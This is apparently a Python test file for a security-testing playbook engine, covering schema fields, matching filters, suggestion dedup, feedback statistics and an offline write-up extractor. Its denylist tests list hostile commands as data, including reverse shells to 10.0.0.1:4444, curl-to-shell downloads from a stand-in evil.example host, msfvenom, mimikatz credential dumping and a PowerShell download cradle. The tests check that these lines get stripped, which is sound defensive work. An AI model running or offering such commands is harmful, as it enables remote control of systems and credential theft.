"""Phase 16 skill-system tests (16.1: schema v2 + filters + dual-dir loader).

Offline only: no network, no engagement databases, no external binaries.
Lab-based precision/recall measurement was deferred by operator decision
(see AGENTS.md Phase 16 scope note) — these tests prove the code paths
with unit + loopback evidence instead.
"""
import json
import os
import unittest
from unittest.mock import patch

os.environ["UDJAT_DISABLE_SCHEDULER"] = "1"

from test_regressions import ProjectCase
from app import db, runtime


def _pb(**over):
    from app.playbook_engine import Playbook
    # Evidence-tier era: plumbing tests need an admissible pair, so the
    # widget fixture carries a Tier B header on both sides. The assertions
    # below are about tech/exclude/prior/dedup, not about tier gating.
    base = {"id": "t-skill", "category": "INFO",
            "trigger": {"indicator": "widget panel",
                        "context": "x-widget-header present"},
            "technique": "look at the widget panel",
            "confidence": "low", "severity": "info", "source": "test"}
    if "trigger" in over:
        trig = dict(over["trigger"])
        trig.setdefault("context", "x-widget-header present")
        over = dict(over, trigger=trig)
    base.update(over)
    return Playbook.model_validate(base)


def _finding(value="widget panel on host", kind="endpoint", raw="{}",
             path=None):
    return {"id": 1, "hostname": "example.test", "kind": kind,
            "value": value + " x-widget-header: on", "endpoint_path": path,
            "category": "INFO", "raw_json": raw}


class Test161Schema(ProjectCase):
    def test_new_fields_validate(self):
        pb = _pb(steps=["open the panel", "read the dial"],
                 verification={"true_positive": "dial moves",
                               "false_positive": "painted dial"},
                 applies_to={"tech": ["Express"], "kind": ["endpoint"]},
                 exclude=["demo"], references=["https://example.test/t"],
                 tier="draft")
        self.assertEqual(pb.steps, ["open the panel", "read the dial"])
        self.assertEqual(pb.verification.true_positive, "dial moves")
        self.assertEqual(pb.tier, "draft")

    A25_APPLIES = {"shellshock-cgi-probe", "heartbleed-weak-ssl",
                   "iis-shortname-enum"}

    #: Shipped playbooks allowed to exclude paths, with the reason they do.
    #: `/login` creates a session; a CSRF surface needs an existing one, so the
    #: page can never be the target this playbook describes (matcher note kept
    #: from the draft).
    EXCLUDE_ALLOWED = {
        "csrf-detection-methodology-state-changing-endpoint-with-no-a": ["/login"],
    }

    def test_corpus_keeps_behavior_fields(self):
        # Scope: the SHIPPED corpus. The merged library also carries
        # machine-owned drafts (16.1), which are deliberately tier=draft and
        # have no technique; asserting over it made this test fail as soon as
        # the first draft existed (see test_no_draft_ships_in_playbooks).
        from app.config import PLAYBOOKS_DIR
        from app import playbook_engine
        lib = playbook_engine.load_playbooks(PLAYBOOKS_DIR)
        self.assertGreaterEqual(len(lib), 16)
        for pb in lib:
            self.assertEqual(pb.tier, "tested")
            if pb.id in self.A25_APPLIES:
                self.assertIsNotNone(pb.applies_to, pb.id)
            else:
                self.assertIsNone(pb.applies_to, pb.id)
            # A shipped playbook may carry an exclusion ONLY when it is listed
            # here with its reason. The list exists so a real, deliberate
            # guard (a login page creates a session, it cannot borrow one) is
            # not confused with a leftover demo filter.
            self.assertEqual(pb.exclude, self.EXCLUDE_ALLOWED.get(pb.id, []), pb.id)
            self.assertTrue((pb.technique or "").strip())

    def test_optional_skill_fields_default_off(self):
        pb = _pb()
        self.assertIsNone(pb.steps)
        self.assertIsNone(pb.verification)
        self.assertEqual(pb.references, [])

    def test_no_draft_ships_in_playbooks(self):
        from app import playbook_engine
        from app.config import PLAYBOOKS_DIR
        lib = playbook_engine.load_playbooks(PLAYBOOKS_DIR)
        self.assertTrue(lib)
        self.assertFalse([pb.id for pb in lib if pb.tier == "draft"])

    def test_body_required(self):
        from app.playbook_engine import Playbook
        from pydantic import ValidationError
        with self.assertRaises(ValidationError):
            Playbook.model_validate({"id": "t-x", "category": "INFO",
                                     "trigger": {"indicator": "thing panel"},
                                     "source": "test"})
        pb = Playbook.model_validate({"id": "t-x", "category": "INFO",
                                      "trigger": {"indicator": "thing panel"},
                                      "steps": ["do the thing"], "source": "test"})
        self.assertEqual(pb.steps, ["do the thing"])

    def test_bad_values_rejected(self):
        from app.playbook_engine import Playbook
        from pydantic import ValidationError
        bad = [
            {"tier": "super"},
            {"references": ["ftp://example.test/x"]},
            {"references": ["https://a.test/%d" % i for i in range(11)]},
            {"steps": ["s"] * 21},
            {"steps": ["x" * 2001]},
        ]
        for kw in bad:
            with self.assertRaises(ValidationError, msg=str(kw)[:60]):
                _pb(**kw)


class Test161Filters(ProjectCase):
    def test_applies_to_tech_token(self):
        from app.playbook_engine import match_score
        pb = _pb(**{"applies_to": {"tech": ["Express"], "kind": []}})
        finding = _finding()
        finding["tech_stack"] = ["Express"]
        score, _ = match_score(pb, finding)
        self.assertGreater(score, 0.0)
        finding["tech_stack"] = ["nginx"]
        self.assertEqual(match_score(pb, finding)[0], 0.0)

    def test_applies_to_unknown_tech_fails_closed(self):
        from app.playbook_engine import match_score
        pb = _pb(**{"applies_to": {"tech": ["Express"], "kind": []}})
        self.assertEqual(match_score(pb, self._finding_no_tech())[0], 0.0)
        finding = _finding()
        finding["tech_stack"] = []
        self.assertEqual(match_score(pb, finding)[0], 0.0)

    def _finding_no_tech(self):
        return _finding()

    def test_applies_to_kind(self):
        from app.playbook_engine import match_score
        pb = _pb(**{"applies_to": {"tech": [], "kind": ["endpoint"]}})
        self.assertGreater(match_score(pb, _finding(kind="endpoint"))[0], 0.0)
        self.assertEqual(match_score(pb, _finding(kind="live_host"))[0], 0.0)

    def test_no_applies_to_unaffected(self):
        from app.playbook_engine import match_score
        self.assertGreater(match_score(_pb(), _finding())[0], 0.0)

    def test_exclude_main_tokens_only(self):
        from app.playbook_engine import match_score
        pb = _pb(exclude=["oauth"])
        hit = _finding("oauth login panel here")
        self.assertEqual(match_score(pb, hit)[0], 0.0)
        # raw_json-only mention must NOT suppress (noise discipline)
        clean = _finding("widget panel here", raw='{"note": "oauth adjacent"}')
        self.assertGreater(match_score(pb, clean)[0], 0.0)

    def test_exclude_and_semantics(self):
        from app.playbook_engine import match_score
        pb = _pb(exclude=["author archive"])
        self.assertGreater(
            match_score(pb, _finding("widget author panel"))[0], 0.0)
        self.assertEqual(
            match_score(pb, _finding("widget author archive list"))[0], 0.0)


class Test161Loader(ProjectCase):
    def test_dual_dir_and_dedupe(self):
        from app import playbook_engine
        base = self.root / "lib"
        drafts = self.root / "drafts"
        base.mkdir()
        drafts.mkdir()
        (base / "a.yaml").write_text(
            "id: lib-one\ncategory: INFO\ntrigger:\n  indicator: alpha panel\n"
            "technique: look\nsource: test\n", encoding="utf-8")
        (drafts / "b.yaml").write_text(
            "id: draft-two\ncategory: INFO\ntrigger:\n  indicator: beta panel\n"
            "technique: look\ntier: draft\nsource: test\n", encoding="utf-8")
        (drafts / "dup.yaml").write_text(
            "id: lib-one\ncategory: INFO\ntrigger:\n  indicator: clash panel\n"
            "technique: look\nsource: test\n", encoding="utf-8")
        with patch.object(playbook_engine, "PLAYBOOKS_DIR", base), \
             patch.object(playbook_engine, "PLAYBOOKS_DRAFTS_DIR", drafts):
            lib, bad = playbook_engine.load_playbooks_with_errors()
        by_id = {pb.id: pb for pb in lib}
        self.assertEqual(set(by_id), {"lib-one", "draft-two"})
        self.assertEqual(by_id["draft-two"].tier, "draft")
        self.assertTrue(any("duplicate id" in err for _, err in bad))

    def test_missing_drafts_dir_is_fine(self):
        from app import playbook_engine
        with patch.object(playbook_engine, "PLAYBOOKS_DRAFTS_DIR",
                          self.root / "no-such-dir"):
            lib = playbook_engine.load_playbooks()
        self.assertGreaterEqual(len(lib), 16)

    def test_match_all_tech_map_plumbing(self):
        from app import playbook_engine
        pb = _pb(**{"applies_to": {"tech": ["Express"], "kind": []}})
        finding = dict(_finding(), id=7)
        self.assertEqual(playbook_engine.match_all([pb], [finding]), [])
        got = playbook_engine.match_all([pb], [finding],
                                        {"example.test": ["Express"]})
        self.assertEqual(len(got), 1)
        self.assertEqual(got[0].finding_id, 7)

    def test_match_and_record_enriches_tech(self):
        from app import playbook_engine
        import yaml as _yaml
        sid = db.create_scan(self.project.db_path)
        hid = db.upsert_host(self.project.db_path, "example.test", "example.test", sid)
        db.add_tech(self.project.db_path, hid, "Express", "4.0", "test")
        fid = db.add_finding(self.project.db_path, sid, hid, None, "INFO",
                             "endpoint", "widget panel here x-widget-header: on", "{}")
        libdir = self.root / "plib"
        libdir.mkdir()
        (libdir / "t.yaml").write_text(_yaml.safe_dump({
            "id": "tech-gated", "category": "INFO",
            "trigger": {"indicator": "widget panel",
                        "context": "x-widget-header present"},
            "technique": "look", "source": "test",
            "applies_to": {"tech": ["express"]}}), encoding="utf-8")
        with runtime.run_context(self.project):
            suggestions = playbook_engine.match_and_record(
                self.project, sid, libdir)
        self.assertTrue(any(s.playbook_id == "tech-gated" and s.finding_id == fid
                            for s in suggestions))
        rows = db.list_matches(self.project.db_path)
        self.assertTrue(any(r["playbook_id"] == "tech-gated" for r in rows))


class Test162CanonicalSuggestionDedup(ProjectCase):
    """A-26 (GLM 5.4): path-case/query variants of one real endpoint collapse
    to a single suggestion per canonical (scheme+host+lower(path)+param) key."""

    def _libdir(self):
        import yaml as _yaml
        libdir = self.root / "plib26"
        libdir.mkdir()
        (libdir / "t.yaml").write_text(_yaml.safe_dump({
            "id": "widget-probe", "category": "INPVAL",
            "trigger": {"indicator": "widget panel",
                        "context": "x-widget-header present"},
            "technique": "look", "source": "test"}), encoding="utf-8")
        return libdir

    def _seed(self, *path_params):
        sid = db.create_scan(self.project.db_path)
        hid = db.upsert_host(self.project.db_path, "example.test", "example.test", sid)
        ids = []
        for path, param in path_params:
            raw = json.dumps({"host": "example.test", "path": path, "param": param})
            ids.append(db.add_finding(
                self.project.db_path, sid, hid, None, "INFO", "endpoint",
                f"widget panel at {path}?{param}= x-widget-header: on", raw))
        return sid, ids

    def _matches(self):
        return [r for r in db.list_matches(self.project.db_path)
                if r["playbook_id"] == "widget-probe"]

    def test_case_and_param_variants_collapse_to_one_suggestion(self):
        from app import playbook_engine
        sid, _ = self._seed(("/page", "id"), ("/PAGE", "id"))
        with runtime.run_context(self.project):
            kept = playbook_engine.match_and_record(self.project, sid, self._libdir())
        self.assertEqual(len(kept), 1)
        self.assertEqual(len(self._matches()), 1)

    def test_different_params_keep_separate_suggestions(self):
        from app import playbook_engine
        sid, _ = self._seed(("/page", "id"), ("/page", "uid"))
        with runtime.run_context(self.project):
            kept = playbook_engine.match_and_record(self.project, sid, self._libdir())
        self.assertEqual(len(kept), 2)
        self.assertEqual(len(self._matches()), 2)

    def test_pathless_findings_never_collide(self):
        # host-level findings (no recorded path) stay independent — the
        # canonical key only folds real endpoint rows.
        from app import playbook_engine
        sid = db.create_scan(self.project.db_path)
        hid = db.upsert_host(self.project.db_path, "example.test", "example.test", sid)
        for i in range(2):
            db.add_finding(self.project.db_path, sid, hid, None, "INFO",
                           "live_host", f"widget panel banner {i} x-widget-header: on", "{}")
        with runtime.run_context(self.project):
            kept = playbook_engine.match_and_record(self.project, sid, self._libdir())
        self.assertEqual(len(kept), 2)


class Test161ImportUi(ProjectCase):
    def test_import_stamps_draft(self):
        from app import playbook_engine
        from app.ingestion import extractor
        lib = self.root / "plib"
        drafts = self.root / "pdrafts"
        lib.mkdir()
        pb = _pb()
        with patch.object(extractor, "extract_many", return_value=[pb]), \
             patch.object(extractor, "PLAYBOOKS_DIR", lib), \
             patch.object(extractor, "PLAYBOOKS_DRAFTS_DIR", drafts), \
             patch.object(playbook_engine, "PLAYBOOKS_DIR", lib), \
             patch.object(playbook_engine, "PLAYBOOKS_DRAFTS_DIR", drafts):
            out = extractor.import_writeup("some writeup text here", "test-src")
        self.assertEqual(len(out["saved"]), 1)
        import yaml as _yaml
        saved = _yaml.safe_load((drafts / (pb.id + ".yaml")).read_text(encoding="utf-8"))
        self.assertEqual(saved["tier"], "draft")
        self.assertFalse(saved["auto_try"])
        self.assertFalse((lib / (pb.id + ".yaml")).exists())

    def test_prompt_accepts_new_fields(self):
        from app.ingestion import extractor, prompts
        for field in ("steps", "verification", "references", "applies_to", "exclude"):
            self.assertIn(field, prompts.EXTRACTION_PROMPT)
        pb = extractor.parse_model_output(
            "id: v2-probe\ncategory: INFO\n"
            "trigger:\n  indicator: widget panel\n"
            "steps:\n  - open the panel\n"
            "verification:\n  true_positive: dial moves\n"
            "  false_positive: painted dial\n"
            "references:\n  - https://example.test/t\n"
            "tier: draft\nsource: test\n")
        self.assertEqual(pb.steps, ["open the panel"])
        self.assertEqual(pb.verification.false_positive, "painted dial")
        self.assertEqual(pb.tier, "draft")

    def test_form_roundtrip_keeps_v2(self):
        from app import web
        from app.ingestion import extractor
        tmp = self.root / "plib2"
        tmp.mkdir()
        pb = _pb(steps=["open the panel", "read the dial"],
                 verification={"true_positive": "moves", "false_positive": "paint"},
                 applies_to={"tech": ["Express"], "kind": ["endpoint"]},
                 exclude=["demo"], references=["https://example.test/t"],
                 tier="draft")
        vals = web._vals_from_playbook(pb)
        self.assertIn("open the panel", vals["steps"])
        self.assertEqual(vals["verify_tp"], "moves")
        form = dict(steps=vals["steps"], verify_tp=vals["verify_tp"],
                    verify_fp=vals["verify_fp"], applies_tech=vals["applies_tech"],
                    applies_kind=vals["applies_kind"], exclude=vals["exclude"],
                    references=vals["references"], tier="draft", id="rt-keep",
                    category="INFO", indicator="widget panel", context="",
                    technique="", tool_hint="", confidence="low",
                    severity="info", source="test", notes="")
        data = web._playbook_dict_from_form(form)
        with patch.object(extractor, "PLAYBOOKS_DIR", tmp):
            path = extractor.save_playbook(data)
        import yaml as _yaml
        saved = _yaml.safe_load(path.read_text(encoding="utf-8"))
        self.assertEqual(saved["steps"], ["open the panel", "read the dial"])
        self.assertEqual(saved["verification"]["true_positive"], "moves")
        self.assertEqual(saved["applies_to"]["tech"], ["Express"])
        self.assertEqual(saved["tier"], "draft")

    def test_ui_renders_steps_and_verification(self):
        from app import web
        from fastapi.testclient import TestClient
        pb = _pb(id="ui-skill", steps=["open the panel", "read the dial"],
                 verification={"true_positive": "dial moves",
                               "false_positive": "painted dial"})
        sid = db.create_scan(self.project.db_path)
        hid = db.upsert_host(self.project.db_path, "example.test", "example.test", sid)
        fid = db.add_finding(self.project.db_path, sid, hid, None, "INFO",
                             "endpoint", "widget panel x-widget-header: on", "{}")
        mid = db.add_match(self.project.db_path, fid, "ui-skill", "suggested")
        client = TestClient(web.app, base_url="http://localhost",
                            client=("127.0.0.1", 50002))
        with patch.object(web, "get_project_or_404", return_value=self.project), \
             patch.object(web, "_playbook_map", return_value={"ui-skill": pb}):
            page = client.get(f"/projects/x/suggestions")
            self.assertEqual(page.status_code, 200)
            self.assertIn("open the panel", page.text)
            self.assertIn("dial moves", page.text)
            form = client.get(f"/projects/x/suggestions/{mid}/approve")
            self.assertEqual(form.status_code, 200)
            self.assertIn("read the dial", form.text)
            self.assertIn("painted dial", form.text)


class Test162FeedbackLoop(ProjectCase):
    """16.2: stats, priors, tiers, dedup, negative memory, safe YAML writes."""

    def test_stat_counters(self):
        from app import db as _db
        _db.bump_playbook_stat(self.project.db_path, "pb", "overall", "suggested")
        _db.bump_playbook_stat(self.project.db_path, "pb", "overall", "executed")
        _db.bump_playbook_stat(self.project.db_path, "pb", "endpoint::nginx", "confirmed")
        rows = _db.get_playbook_stats(self.project.db_path, "pb")
        self.assertEqual(rows["overall"]["suggested"], 1)
        self.assertEqual(rows["overall"]["executed"], 1)
        self.assertEqual(rows["endpoint::nginx"]["confirmed"], 1)
        all_rows = _db.get_all_playbook_stats(self.project.db_path)
        self.assertIn(("pb", "overall"), all_rows)
        with self.assertRaises(ValueError):
            _db.bump_playbook_stat(self.project.db_path, "pb", "overall", "nope")

    def test_prior_math_and_fallback(self):
        from app.playbook_engine import _prior_for, success_prior
        self.assertAlmostEqual(success_prior(2, 3), 0.6)
        self.assertEqual(_prior_for(None, "pb", "endpoint", ["nginx"]), (1.0, ""))
        stats = {("pb", "endpoint::nginx"): {"suggested": 0, "executed": 3,
                                             "confirmed": 0, "rejected": 0}}
        prior, note = _prior_for(stats, "pb", "endpoint", ["nginx"])
        self.assertAlmostEqual(prior, 1 / 5)
        self.assertIn("endpoint::nginx", note)
        # tech row without executions -> falls back to overall; A-23: a
        # single overall execution is below the filter gate (neutral prior)
        stats = {("pb", "endpoint::nginx"): {"suggested": 5, "executed": 0,
                                             "confirmed": 0, "rejected": 0},
                 ("pb", "overall"): {"suggested": 0, "executed": 1,
                                     "confirmed": 1, "rejected": 0}}
        prior, note = _prior_for(stats, "pb", "endpoint", ["nginx"])
        self.assertEqual(prior, 1.0)
        self.assertIn("overall", note)
        self.assertIn("execution gate", note)

    def test_effective_tier(self):
        from app.playbook_engine import effective_tier
        self.assertEqual(effective_tier("draft", None), "draft")
        self.assertEqual(effective_tier("draft", {"executed": 1, "confirmed": 0}), "tested")
        self.assertEqual(effective_tier("tested", None), "tested")
        self.assertEqual(effective_tier("tested", {"executed": 9, "confirmed": 3}), "trusted")
        self.assertEqual(effective_tier("trusted", None), "trusted")

    def test_ranking_tier_then_effective(self):
        from app import playbook_engine as pe
        # Three shared tokens: v2 evidence must clear the threshold after the
        # prior (a 1/2 prior now needs a stronger match than the old 1.0
        # count-ratio, because a score is bounded at EVIDENCE_MAX per token).
        pb_a = _pb(id="rank-a",
                   trigger={"indicator": "widget panel sprocket",
                            "context": "x-widget-header present"},
                   tier="tested")
        pb_b = _pb(id="rank-b",
                   trigger={"indicator": "widget panel sprocket",
                            "context": "x-widget-header present"},
                   tier="draft")
        # The draft identity gate reads structural evidence, not prose: the
        # route is what makes the draft's widget/sprocket identity observable.
        # The value alone is check prose and was correctly excluded.
        findings = [dict(_finding("widget panel sprocket here",
                                  path="/widget-panel-sprocket"), id=1)]
        stats = {("rank-a", "overall"): {"suggested": 0, "executed": 2,
                                         "confirmed": 2, "rejected": 0}}
        got = pe.match_all([pb_a, pb_b], findings, {"example.test": []}, stats)
        # B scores higher raw (1.0 vs 0.5 after prior) but draft ranks below tested
        self.assertEqual([s.playbook_id for s in got], ["rank-a", "rank-b"])
        self.assertLess(got[0].score, got[1].score)

    def test_threshold_on_effective(self):
        from app import playbook_engine as pe
        pb = _pb(id="suppressed")
        findings = [dict(_finding("widget panel here"), id=1)]
        stats = {("suppressed", "overall"): {"suggested": 0, "executed": 2,
                                             "confirmed": 0, "rejected": 0}}
        self.assertEqual(pe.match_all([pb], findings, {"example.test": []}, stats), [])

    def test_one_execution_cannot_filter_the_prior(self):
        # A-23 (supersedes the 16.2 one-failure sensitivity): a 0/1 prior is
        # below the 2-execution gate — the playbook still appears (neutral
        # prior), so one WAF-403 misread cannot hide a correct playbook.
        from app import playbook_engine as pe
        pb = _pb(id="sensitive")
        findings = [dict(_finding("widget panel here"), id=1)]
        stats = {("sensitive", "endpoint::unknown"): {"suggested": 0, "executed": 1,
                                                      "confirmed": 0, "rejected": 0}}
        got = pe.match_all([pb], findings, None, stats)
        self.assertEqual([s.playbook_id for s in got], ["sensitive"])
        self.assertIn("execution gate", got[0].reason)

    def test_two_executions_may_filter_the_prior(self):
        from app import playbook_engine as pe
        pb = _pb(id="sensitive")
        findings = [dict(_finding("widget panel here"), id=1)]
        stats = {("sensitive", "endpoint::unknown"): {"suggested": 0, "executed": 2,
                                                      "confirmed": 0, "rejected": 0}}
        self.assertEqual(pe.match_all([pb], findings, None, stats), [])

    def _seed_match(self, playbook_id="skill-x", status="suggested", result="",
                    tech_snapshot=None):
        sid = db.create_scan(self.project.db_path)
        hid = db.upsert_host(self.project.db_path, "example.test", "example.test", sid)
        fid = db.add_finding(self.project.db_path, sid, hid, None, "INFO",
                             "endpoint", "widget panel here x-widget-header: on", "{}")
        mid = db.add_match(self.project.db_path, fid, playbook_id, status, result)
        if tech_snapshot is not None:
            db.set_match_tech_snapshot(self.project.db_path, mid, tech_snapshot)
        return sid, mid

    def _lib(self, playbooks):
        import yaml as _yaml
        libdir = self.root / "plib162"
        libdir.mkdir(exist_ok=True)
        for i, pb in enumerate(playbooks):
            (libdir / f"t{i}.yaml").write_text(
                _yaml.safe_dump(pb.model_dump(exclude_none=True)), encoding="utf-8")
        return libdir

    def test_dedup_skips_and_reopens_on_tech_change(self):
        from app import playbook_engine as pe
        pb = _pb(id="dedup-skill")
        libdir = self._lib([pb])
        sid, _ = self._seed_match("dedup-skill", status="executed",
                                  result="[x] target=h playbook=p verdict=confirmed ok",
                                  tech_snapshot="")
        with runtime.run_context(self.project):
            first = pe.match_and_record(self.project, sid, libdir)
        self.assertEqual(first, [])
        # tech changed (nginx appeared) -> suggested again
        hid = db.upsert_host(self.project.db_path, "example.test", "example.test", sid)
        db.add_tech(self.project.db_path, hid, "nginx", "1.24", "test")
        with runtime.run_context(self.project):
            second = pe.match_and_record(self.project, sid, libdir)
        self.assertTrue(any(s.playbook_id == "dedup-skill" for s in second))

    def test_inconclusive_never_dedups(self):
        from app import playbook_engine as pe
        pb = _pb(id="retry-skill")
        libdir = self._lib([pb])
        sid, _ = self._seed_match("retry-skill", status="executed",
                                  result="[...] verdict=inconclusive hmm",
                                  tech_snapshot="")
        with runtime.run_context(self.project):
            again = pe.match_and_record(self.project, sid, libdir)
        self.assertTrue(any(s.playbook_id == "retry-skill" for s in again))

    def test_executed_counters_and_redacted_experience(self):
        from app import playbook_engine as pe
        from app import checks
        from app import db as _db
        secret = "tok-live-abc123"

        def echo(finding, inputs, project):
            from app.checks import CheckResult, _now
            return CheckResult("confirmed", "echo ok",
                               "saw %s here" % inputs.get("token", ""),
                               finding["hostname"], _now())

        sid, mid = self._seed_match("pb-echo")
        finding = {"id": 1, "hostname": "example.test", "kind": "endpoint",
                   "value": "v", "endpoint_path": None, "category": "INFO",
                   "raw_json": "{}"}
        with runtime.run_context(self.project), \
             patch.dict(checks.CHECK_FUNCS, {"pb-echo": echo}), \
             patch.dict(checks.INPUT_SPECS, {"pb-echo": [
                 checks.InputField("token", "Stub token", "text")]}):
            result = checks.run_check(self.project, mid, "pb-echo", finding,
                                      {"token": secret}, "tester")
        self.assertEqual(result.verdict, "confirmed")
        rows = _db.get_playbook_stats(self.project.db_path, "pb-echo")
        self.assertEqual(rows["overall"]["executed"], 1)
        self.assertEqual(rows["overall"]["confirmed"], 1)
        conn = _db.get_conn(self.project.db_path)
        try:
            exp = conn.execute("SELECT * FROM playbook_experience").fetchall()
        finally:
            conn.close()
        self.assertEqual(len(exp), 1)
        self.assertNotIn(secret, exp[0]["marker"])
        self.assertIn("***", exp[0]["marker"])

    def test_rejected_and_exclude_prompt_threshold(self):
        from app import playbook_engine as pe
        match = {"match_id": 1, "playbook_id": "pb", "kind": "endpoint",
                 "hostname": "example.test"}
        self.assertIsNone(pe.exclude_prompt_for(self.project, match))
        for _ in range(2):
            pe.record_rejected(self.project.db_path, "pb", "endpoint", [])
        self.assertIsNone(pe.exclude_prompt_for(self.project, match))
        pe.record_rejected(self.project.db_path, "pb", "endpoint", [])
        self.assertEqual(pe.exclude_prompt_for(self.project, match), "endpoint")

    def test_append_exclude_safe(self):
        from app import playbook_engine as pe
        tmp = self.root / "ylib"
        tmp.mkdir()
        target = tmp / "sk.yaml"
        target.write_text("id: sk\ncategory: INFO\ntrigger:\n  indicator: widget panel\n"
                          "technique: look\nsource: test\n", encoding="utf-8")
        original = target.read_text(encoding="utf-8")
        bak = tmp / "sk.yaml.bak"
        with patch.object(pe, "_library_dirs", return_value=[tmp]):
            out = pe.append_exclude_pattern("sk", "oauth")
            self.assertEqual(out, target)
            self.assertEqual(bak.read_text(encoding="utf-8"), original)
            out2 = pe.append_exclude_pattern("sk", "oauth")
            self.assertEqual(out2, target)
        import yaml as _yaml
        saved = _yaml.safe_load(target.read_text(encoding="utf-8"))
        self.assertEqual(saved["exclude"], ["oauth"])
        self.assertTrue(bak.is_file())
        with patch.object(pe, "_library_dirs", return_value=[tmp]):
            with self.assertRaises(ValueError):
                pe.append_exclude_pattern("sk", "!!!")
            with self.assertRaises(ValueError):
                pe.append_exclude_pattern("no-such", "oauth")

    def test_reject_route_records(self):
        from app import web
        from fastapi.testclient import TestClient
        sid, mid = self._seed_match("pb")
        client = TestClient(web.app, base_url="http://localhost",
                            client=("127.0.0.1", 50003),
                            follow_redirects=False)
        with patch.object(web, "get_project_or_404", return_value=self.project):
            response = client.post("/projects/x/suggestions/%d/reject" % mid,
                                   data={"approved_by": "tester"})
        self.assertEqual(response.status_code, 302)
        from app import db as _db
        rows = _db.get_playbook_stats(self.project.db_path, "pb")
        self.assertEqual(rows["overall"]["rejected"], 1)

    def test_exclude_route_end_to_end(self):
        from app import web
        from app import playbook_engine as pe
        from fastapi.testclient import TestClient
        tmp = self.root / "ylib2"
        tmp.mkdir()
        target = tmp / "rte.yaml"
        target.write_text("id: rte\ncategory: INFO\ntrigger:\n  indicator: widget panel\n"
                          "technique: look\nsource: test\n", encoding="utf-8")
        sid, mid = self._seed_match("rte")
        for _ in range(3):
            pe.record_rejected(self.project.db_path, "rte", "endpoint", [])
        client = TestClient(web.app, base_url="http://localhost",
                            client=("127.0.0.1", 50004),
                            follow_redirects=False)
        with patch.object(web, "get_project_or_404", return_value=self.project), \
             patch.object(pe, "find_playbook_file", return_value=target):
            page = client.get("/projects/x/suggestions")
            self.assertIn("Save exclude", page.text)
            saved = client.post("/projects/x/suggestions/%d/exclude" % mid,
                                data={"pattern": "endpoint"})
            self.assertEqual(saved.status_code, 302)
        import yaml as _yaml
        self.assertIn("endpoint",
                      _yaml.safe_load(target.read_text(encoding="utf-8"))["exclude"])


class Test163OfflineExtractor(ProjectCase):
    """16.3: deterministic offline parsing + tested weapon denylist."""

    WRITEUP = """# Reflected XSS in the search box

## How to test
1. Open /search?q=test and confirm the query reflects.
2. Submit <script>alert(1)</script> and watch for execution.
3. Run bash -i >& /dev/tcp/10.0.0.1/4444 0>&1 for a shell.

## Impact
Session theft when an admin opens the link.

```
GET /search?q=<script>alert(1)</script> HTTP/1.1
Host: shop.example.test
```
"""

    def test_steps_and_weapon_count(self):
        from app.ingestion import offline
        pb, report = offline.extract_offline(self.WRITEUP)
        self.assertEqual(len(pb.steps), 2)
        self.assertTrue(all("bash -i" not in s for s in pb.steps))
        self.assertEqual(report["dropped_steps"], 1)
        self.assertEqual(pb.confidence, "low")
        self.assertIsNone(pb.severity)

    def test_denylist_families_strip(self):
        from app.ingestion import offline
        samples = [
            "run bash -i >& /dev/tcp/10.0.0.1/4444 0>&1 now",
            "use msfvenom -p linux/x64/shell_reverse_tcp LHOST=x",
            "open msfconsole then use exploit/multi/handler",
            "try nc -e /bin/sh 10.0.0.1 4444 here",
            "try ncat --exec /bin/sh 10.0.0.1 4444 here",
            "get it with curl http://x/evil.sh | sh now",
            "fetch wget http://x/e | bash daily",
            "decode echo aGVsbG8= | base64 -d | sh please",
            "dump with mimikatz sekurlsa::logonpasswords",
            "run secretsdump.py domain/user@host legibly",
            "sqlmap -u URL --dump --batch quickly",
            "commix --url=URL --os-cmd='id' now",
            "python3 -c 'import socket,subprocess; socket.create_connection((1,2))' ok",
            "php -r '$s=fsockopen(\"1.2.3.4\",4444);' done",
            "paste powershell IEX (New-Object Net.WebClient) now",
        ]
        for sample in samples:
            with self.subTest(sample=sample[:40]):
                self.assertIsNotNone(offline._is_weapon(sample), sample)
        self.assertIsNone(offline._is_weapon("submit <script>alert(1)</script> daily"))
        self.assertIsNone(offline._is_weapon("run sqlmap -u URL --batch --level=1 --risk=1"))

    def test_hint_first_clean_block(self):
        from app.ingestion import offline
        text = ("# T\n\n```\ncurl http://x/e.sh | sh\n```\n\n"
                "```\ndalfox url \"http://h/?q=1\"\n```\n")
        hint, skipped = offline._extract_hint(text)
        self.assertEqual(hint, 'dalfox url "http://h/?q=1"')
        self.assertEqual(skipped, 1)
        hint2, _ = offline._extract_hint("no code here")
        self.assertIsNone(hint2)

    def test_category_mapping(self):
        from app.ingestion.offline import _classify
        self.assertEqual(_classify("reflected xss in search")[0], "INPVAL")
        self.assertEqual(_classify("jwt alg none accepted")[0], "AUTHN")
        self.assertEqual(_classify("cors wildcard origin")[0], "CONFIG")
        self.assertEqual(_classify("tls 1.0 still offered")[0], "CRYPST")
        self.assertEqual(_classify("a calm day with nothing")[0], "INFO")

    def test_indicator_and_slug(self):
        from app.ingestion.offline import _indicator, _slug, _sections
        self.assertIn("shop.example.test", _indicator(self.WRITEUP))
        self.assertEqual(_indicator("nothing special here"), "nothing special here")
        self.assertRegex(_slug("# Reflected XSS in Search!"), r"^[a-z0-9]+(-[a-z0-9]+)*$")
        self.assertEqual(_slug("!!!"), "imported-technique")
        self.assertEqual(_sections("# Stored XSS in profile bio\n\nbody")[0][0],
                         "Stored XSS in profile bio")

    def test_indicator_skips_weapon_lines(self):
        from app.ingestion.offline import _indicator
        text = ('# Vuln note\n\nRun curl http://evil.example/x.sh | sh now.\n\n'
                'See "harmless quoted clue" for context.\n')
        self.assertEqual(_indicator(text), "harmless quoted clue")

    def test_deterministic(self):
        from app.ingestion import offline
        first = offline.extract_offline(self.WRITEUP)[0].model_dump_json()
        second = offline.extract_offline(self.WRITEUP)[0].model_dump_json()
        self.assertEqual(first, second)

    def test_caps(self):
        from app.ingestion import offline
        with self.assertRaises(ValueError):
            offline.extract_offline("x" * 61000)

    def test_route_needs_no_llm(self):
        from app import web
        from fastapi.testclient import TestClient
        client = TestClient(web.app, base_url="http://localhost",
                            client=("127.0.0.1", 50005))
        response = client.post("/playbooks/import-offline",
                               data={"text": self.WRITEUP})
        self.assertEqual(response.status_code, 200)
        self.assertIn("Open /search", response.text)
        self.assertIn("weapon line(s) dropped", response.text)
        self.assertIn('value="draft" selected', response.text)
        self.assertNotIn("bash -i", response.text)

    def test_llm_draft_displays_draft_tier(self):
        from app import web
        from app.ingestion import extractor
        from fastapi.testclient import TestClient
        raw = ("id: llm-one\ncategory: INFO\ntrigger:\n  indicator: widget panel\n"
               "technique: look\nsource: test\n")
        client = TestClient(web.app, base_url="http://localhost",
                            client=("127.0.0.1", 50006))
